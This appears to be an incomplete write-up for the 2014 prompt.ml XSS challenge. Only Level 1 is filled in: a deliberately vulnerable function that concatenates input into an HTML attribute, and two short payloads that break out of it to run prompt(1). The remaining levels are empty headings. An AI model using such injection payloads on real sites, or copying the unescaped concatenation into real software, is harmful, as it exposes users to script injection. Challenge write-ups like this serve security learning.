# prompt.ml
16-Level XSS Challenge held in summer 2014 (+1 Hidden Level)

## Level 1

Level 1 is a basic warm-up that requires the user to simply inject active HTML executing `prompt(1)`. The magic is however hidden in the length of the submission. While most browsers allow to execute `prompt(1)` using 24 characters, some do allow for significantly less using an interesting trick on MSIE.

### Code

```
function escape(input) {
    // warm up
    // script should be executed without user interaction
    return '<input type="text" value="' + input + '">';
}
```

### Solutions

```
"><svg/onload=prompt(1)>
```
SVG is always good for a short and crisp attack vector. This one works with **24 characters** and was found by an overwhelming amount of participants.

```
"onresize=prompt(1)>
```
Not too well-known is however, that MSIE, once loaded in IE10 document mode, fires *resize*-events for almost anything in the markup tree. This allows for another shortening, down to **20 characters**.

### Background Info

## Level 2

### Code

### Solutions

### Background Info

## Level 3

### Code

### Solutions

### Background Info

## Level 4

### Code

### Solutions

### Background Info

## Level 5

### Code

### Solutions

### Background Info

## Level 6

### Code

### Solutions

### Background Info

## Level 7

### Code

### Solutions

### Background Info

## Level 8

### Code

### Solutions

### Background Info

## Level 9

### Code

### Solutions

### Background Info

## Level 10

### Code

### Solutions

### Background Info

## Level 11

### Code

### Solutions

### Background Info

## Level 12

### Code

### Solutions

### Background Info

## Level 13

### Code

### Solutions

### Background Info

## Level 14

### Code

### Solutions

### Background Info

## Level 15

### Code

### Solutions

### Background Info

## Level 16

### Code

### Solutions

### Background Info

## Hidden Level

### Code

### Solutions

### Background Info